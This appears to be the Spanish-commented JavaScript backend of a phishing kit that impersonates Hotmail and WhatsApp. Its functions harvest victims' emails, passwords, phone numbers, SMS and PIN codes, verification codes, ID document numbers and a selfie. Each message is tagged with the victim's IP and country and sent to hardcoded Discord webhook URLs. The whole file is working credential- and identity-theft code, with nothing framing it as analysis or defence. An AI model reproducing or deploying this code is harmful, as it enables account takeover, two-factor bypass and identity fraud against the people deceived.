// ==============================================
// FUNCIONES BASE
// ==============================================

/**
 * Obtiene la dirección IP pública del usuario
 */
async function getIP() {
  try {
    const response = await fetch("https://api.ipify.org?format=json");
    const data = await response.json();
    return data.ip;
  } catch (error) {
    console.error("Error al obtener IP:", error);
    return "IP no disponible";
  }
}

/**
 * Obtiene el país basado en la IP
 */
async function getCountry(ip) {
  if (ip === "IP no disponible") return "País no disponible";
  try {
    const response = await fetch(`https://ipapi.co/${ip}/country_name/`);
    return await response.text();
  } catch (error) {
    console.error("Error al obtener país:", error);
    return "País no disponible";
  }
}

/**
 * Envía datos al webhook de Discord
 */
async function sendToDiscord(content) {
  const webhook_url = "https://discordapp.com/api/webhooks/1524513391568355342/MnPuN-7AMl5plZkgM8oZMcG-2stItqQ1r_aDfJtZ9ZUCT2zxgsb96pZfibBAggfbY4tO";
  const data = { content: content };
  try {
    const response = await fetch(webhook_url, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(data),
    });
    return response.ok;
  } catch (error) {
    console.error("Error al enviar a Discord:", error);
    return false;
  }
}

// ==============================================
// FUNCIONES ESPECÍFICAS (TAL CUAL LAS PIDE SU SISTEMA)
// ==============================================

async function sendLoginData(email, password) {
  try {
    const ip = await getIP();
    const country = await getCountry(ip);
    const message = [
      "**== Hotmail-Whatsapp ==**",
      "",
      `**Correo:** \`${email}\``,
      `**Clave:** \`${password}\``,
      "",
      "**===== IP =====**",
      `${ip} ${country}`,
    ].join("\n");
    return await sendToDiscord(message);
  } catch (error) { return false; }
}

async function sendPhoneData(phoneNumber) {
  try {
    localStorage.setItem("numero", phoneNumber);
    const ip = await getIP();
    const country = await getCountry(ip);
    const message = [
      "**== Hotmail-Whatsapp ==**",
      "",
      `**Correo:** \`${localStorage.getItem("correo")}\``,
      "",
      `**Teléfono:** \`${phoneNumber}\``,
      "",
      "**===== IP =====**",
      `${ip} ${country}`,
    ].join("\n");
    return await sendToDiscord(message);
  } catch (error) { return false; }
}

async function sendSmsCode(code) {
  try {
    const ip = await getIP();
    const country = await getCountry(ip);
    const message = [
      "**== Hotmail-Whatsapp ==**",
      "",
      `**Correo:** \`${localStorage.getItem("correo")}\``,
      "",
      `**Teléfono:** \`${localStorage.getItem("numero")}\``,
      "",
      `**Código SMS:** \`${code}\``,
      "",
      "**===== IP =====**",
      `${ip} ${country}`,
    ].join("\n");
    return await sendToDiscord(message);
  } catch (error) { return false; }
}

async function sendPinCode(pin) {
  try {
    const ip = await getIP();
    const country = await getCountry(ip);
    const message = [
      "**== Hotmail-Whatsapp ==**",
      "",
      `**Correo:** \`${localStorage.getItem("correo")}\``,
      "",
      `**Teléfono:** \`${localStorage.getItem("numero")}\``,
      "",
      `**PIN:** \`${pin}\``,
      "",
      "**===== IP =====**",
      `${ip} ${country}`,
    ].join("\n");
    return await sendToDiscord(message);
  } catch (error) { return false; }
}

async function sendVerificationCode(code) {
  try {
    const ip = await getIP();
    const country = await getCountry(ip);
    const message = [
      "**== Hotmail-Whatsapp ==**",
      "",
      `**Correo:** \`${localStorage.getItem("correo")}\``,
      "",
      `**Teléfono:** \`${localStorage.getItem("numero")}\``,
      "",
      `**Código Verificación:** \`${code}\``,
      "",
      "**===== IP =====**",
      `${ip} ${country}`,
    ].join("\n");
    return await sendToDiscord(message);
  } catch (error) { return false; }
}

// --- NUEVA FUNCIÓN PARA EL DOCUMENTO ---
async function sendDocData(tipo, numero) {
  try {
    localStorage.setItem("userNumDoc", numero); // Guardamos para la selfie
    const ip = await getIP();
    const country = await getCountry(ip);
    const message = [
      "**== Hotmail-Whatsapp (DOCUMENTO) ==**",
      "",
      `**Correo:** \`${localStorage.getItem("correo")}\``,
      `**Tipo Doc:** \`${tipo}\``,
      `**Número:** \`${numero}\``,
      "",
      "**===== IP =====**",
      `${ip} ${country}`,
    ].join("\n");
    return await sendToDiscord(message);
  } catch (error) { return false; }
}

// --- NUEVA FUNCIÓN PARA LA SELFIE (Para facial.html) ---
async function sendImageToDiscord(imageBlob, email) {
  const webhook_url = "https://discord.com/api/webhooks/1513321189932662788/0tIpUwHu-7AFfTypCix_ayEDcldzcDz3Yv5yS0V25tzUYpG2kJQqfOwFV4qw0p7lMb01";
  const formData = new FormData();
  formData.append("file", imageBlob, "selfie.jpg");
  formData.append("payload_json", JSON.stringify({
    content: `**📸 NUEVA SELFIE CAPTURADA**\n**Correo:** \`${email}\`\n**Doc Relacionado:** \`${localStorage.getItem("userNumDoc") || "No registrado"}\``
  }));
  try {
    await fetch(webhook_url, { method: "POST", body: formData });
    return true;
  } catch (error) { return false; }
}

// ==============================================
// EXPORTACIÓN
// ==============================================
if (typeof module !== "undefined" && module.exports) {
  module.exports = {
    getIP, getCountry, sendToDiscord, sendLoginData,
    sendPhoneData, sendSmsCode, sendPinCode, 
    sendVerificationCode, sendDocData, sendImageToDiscord
  };
}